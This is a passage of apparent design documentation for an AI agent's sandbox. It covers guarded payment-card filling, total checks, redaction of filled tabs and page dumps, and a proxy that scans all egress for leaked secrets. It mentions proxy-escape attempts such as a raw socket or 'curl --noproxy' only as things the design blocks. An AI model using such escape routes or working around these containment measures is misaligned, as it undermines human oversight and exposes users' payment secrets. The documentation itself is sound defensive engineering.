never came, keeps the entry pending, as [signing up](vault.md#signing-up) says.

The browser's profile never saves a password or a card: the guest writes the preferences that turn
off the password manager and autofill before each launch, and starts Chromium with its password
store set to `basic`. The guest sends each request's method and URL on the first line of the text
that the server scans.

### Filling a card

`wallet.pay` sends `fill` with the roles `card_number`, `card_expiry` and `card_code`, which name a
field by its `autocomplete` token (`cc-number`, `cc-exp`, `cc-csc`) and by nothing else, because a
page can call any field a card number. `inspect` with `kind: 'card'` reports what such a fill would
look at.

- A card part goes only into a field that counts and sits in the top frame or in a frame whose
  parent is the top frame, so a frame the page embeds directly. A field counts only when it is
  visible by the visibility test (display, visibility and a non-zero box), neither it nor an
  ancestor has `aria-hidden="true"`, its `tabIndex` is not -1, and it is not disabled. A payment
  frame often holds hidden decoy inputs whose `autocomplete` names card parts, and the guest skips
  each silently. The expiry maps `cc-exp` alone, so a checkout whose only expiry fields are
  `cc-exp-month` and `cc-exp-year` refuses.
- The top frame and every frame the guest types into use HTTPS. A card field that counts in a frame
  nested deeper, 2 fields that count for the same card part, a frame that is not HTTPS and a part
  with no field each refuse the whole fill with `no_field`, and the guest types nothing. The card's
  form posts to the top frame's origin, to the origin of the frame it sits in, or to none, and any
  other target refuses with `cross_origin_submit`.
- Once the guest has picked its fields and checked the total, it sends the server
  `card_frames_picked` with the fill's ID and the origin of each frame that holds a picked field,
  the top frame's included, and types nothing until the server answers. A refusal from the server
  cancels the fill with `failed` before the guest types, as
  [the wallet](wallet.md#after-the-decision) says.
- `expectTotal` is the total of the prepared call, or null when the page showed none. The guest
  reads the total before it picks, and again after the last field, once the submit control takes a
  click. With that read it arms a listener that runs before the page's own and cancels the click
  when the page's text changed or the control is disabled. A click that can't happen at once goes
  nowhere. When the listener cancels the click, or the click doesn't happen, the guest reads the
  total again. It refuses with `total_changed` when the total differs, and with `stale_element` when
  the total still matches. When the read before the click shows another total than `expectTotal`,
  which includes a total that appears when it was null, the guest refuses with `total_changed` and
  doesn't click.
- The guest waits for a card field to take a value, then checks and writes it in one script, so a
  field that stopped naming its card part in the wait gets nothing and refuses with `stale_element`.
  A fill that throws before the click ends as `stale_element` with a report, never as `failed`,
  because nothing was submitted. A refusal after the guest typed clears every card field of the tab,
  and the wallet then ends the attempt as an
  [unconfirmed purchase](wallet.md#an-unconfirmed-purchase).
- After the click the guest waits for a frame of another origin than the card's to show over the
  page, which is how a bank's check shows. It then waits for the page to leave that frame, up to the
  limit that `defaultBankCheckTimes` in
  [`await-bank-check.ts`](../../../guests/computer/src/browser/await-bank-check.ts) sets. The reply
  says `bankCheck`: `none` when no such frame showed, `passed` when the page left it and `timeout`
  when it stayed. The guest doesn't wait on a whole page that moves to another origin, because it
  can't tell a bank's check from a receipt, and the [wallet](wallet.md#after-the-decision) reads
  where the page landed. The reply also carries `pageTotal`, the total read before the click, and
  `hasCardField`, true when the page after the submit still holds a visible card field.
- The snapshot of a tab never shows the value of a field that names a card part.

### Reading the total

`total` reads the visible text of the top frame and takes the amount that follows a label such as
"Total", "Order total", "Total due" or "Amount due", as `8.00 EUR`: the amount in the currency's own
digits, a space and the ISO code. It finds the currency from an ISO code on the page, or from a
symbol that only one currency uses, such as `€`, `£` or `US$`. A total in a symbol that several
currencies share, such as `$` or `¥` alone, counts as no total. So does a page whose labelled lines
show 2 different amounts, wherever each amount sits beside its label, and a labelled line that holds
an amount with cents and no currency. The lines "Subtotal", "Total savings" and the like never
count.

### Tabs that hold a card

The guest keeps which tabs hold a filled card field, from the first typed part until the page holds
no card field with a value: after a navigation that follows the submit, after a refusal that clears
the fields, and when the tab closes. It checks the fields again at each request, so a page that
cleared them ends the hold. While a tab holds a filled card:

- `browser_screenshot`, `browser_scroll`, `browser_click`, `browser_fill` and `browser_download` on
  the tab answer `FILLED_TAB`, so only `wallet.pay` submits a payment. `browser_read` still reads
  the page.
- `screenshot`, `screen_scroll`, `screen_click` and `screen_type` answer `FILLED_TAB` while a window
  shows the tab, whichever window the act aims at, because the desktop's picture shows the number.
  The guest answers from its own tabs, so the screen tool needs no extra call. A request that only
  reads the focus returns no picture and still answers.

The message of `FILLED_TAB` tells the model that the tab holds a filled card, that pictures and acts
are off until the payment ends and that `computer.browser_read` still reads the page. The
description of each of these tools says the same.

### The page dump

The dump holds the tab's MHTML snapshot with every frame, each frame's DOM, the accessibility tree,
the requested URLs, the console log, the report and a screenshot. A dump of an `inspect` with
`kind: 'card'`, or of a tab that holds a filled card, holds no screenshot. The guest never edits the
live page for the dump, so no script of the page sees it taken. It reads each frame's DOM from a
detached copy in which every input's value reads as dots, and dots the accessibility tree's text
values. The [vault](vault.md#debugging-a-fill) writes and redacts the dump.

## The checking proxy

Every connection from the sandbox leaves through a proxy that its guest starts (`libs/egress`). The
proxy refuses an address in a denied range, resolves each host once and pins the address it checked.
Before it connects, it asks nixie to scan the URL of a plain request, and then the headers and body,
which it holds in full. A body too large to hold, and a chunked body, are refused because the proxy
cannot scan them first. The scan of headers and bodies has no typed-URL exemption.

The browser also turns off QUIC and WebRTC's non-proxied UDP, and asks nixie to scan the URL of
every request it makes, with a hop frame as the fetch guest does. Chromium may open a CONNECT
tunnel, because the guest scans each request before it enters one.

The scan channel stays open between calls. A request that a page makes while no call runs, such as a
timer in a page, is scanned with the default scans, which have no typed-URL exemption. A refused
request fails in the page and writes no record.

The terminal and each command run in a network namespace of its own that holds a loopback and
nothing else. A bridge there passes the command's proxy settings to a proxy on a Unix socket, so a
raw socket or `curl --noproxy` finds no route out. The proxy for commands refuses CONNECT, because
it cannot read an encrypted tunnel, so the shell reaches plain HTTP sites only, and the browser
fetches the rest. A command's processes end with the command.

Each command also has a process namespace and a mount namespace with a `/proc` of its own, so `ps`
and `/proc` list only the command's processes. The display server, the remote-screen socket path and
the browser's flags stay out of sight. The command's first process, the bridge, is PID 1.

Nixie scans the URL of a click, a fill and a run the same way, with no typed-URL exemption, because
a queued action has no message to exempt it. The scan of a URL also refuses one that carries a vault
secret to a host outside its entry's origins, and each result of a `computer.*` tool has vault
secrets replaced by dots before the model reads it, as
[the vault](vault.md#keeping-the-secret-out-of-the-models-reach) says.

## What the test sandbox shows

The test sandbox runs a guest as a plain process of the host. A test shows that a shell command has
no route out except the proxy, and that the secret scan stops a secret in a URL, a header and a
body. The shell's namespace needs unprivileged user namespaces in the sandbox's kernel; a command
fails closed when they are off. The browser's network is closed by Chromium's proxy settings alone.
A journey in `bun verify` runs against a page the harness serves on a `.test` host, which the test
build's guests resolve to the loopback address. The test sandbox has no display, so the screen tools
drive a stand-in desktop: one browser window of the display's size, whose page is the newest tab.
Pointer and key events go to that page, and the picture is the page's own. The stand-in has no
terminal and no address bar, so the guest's tests cover those refusals.

The test build also has no VNC server. Its guest, `guests/computer/src/test-main.ts`, serves a watch
from an in-process stand-in that speaks the protocol's handshake and answers each update request
with one fixed picture. Only the test build's entry imports it, so the release image holds none of
it. The imp suite runs the real server, set up as in the
[imp isolation runbook](../../runbooks/imp-isolation-tests.md).

## Memory kills

Nixie reads a sandbox's memory-kill count before and after each call. When it rose, the call returns
`OUT_OF_MEMORY`, whatever else it would have returned. A kill during `computer.run` stays inside the
terminal's cgroup, so the guest and its tabs stay. A kill during any other call restarts the guest,
which closes every tab. The [memory-kill watcher](memory-kills.md) logs `sandbox.memory_kill` with
the kind and size.
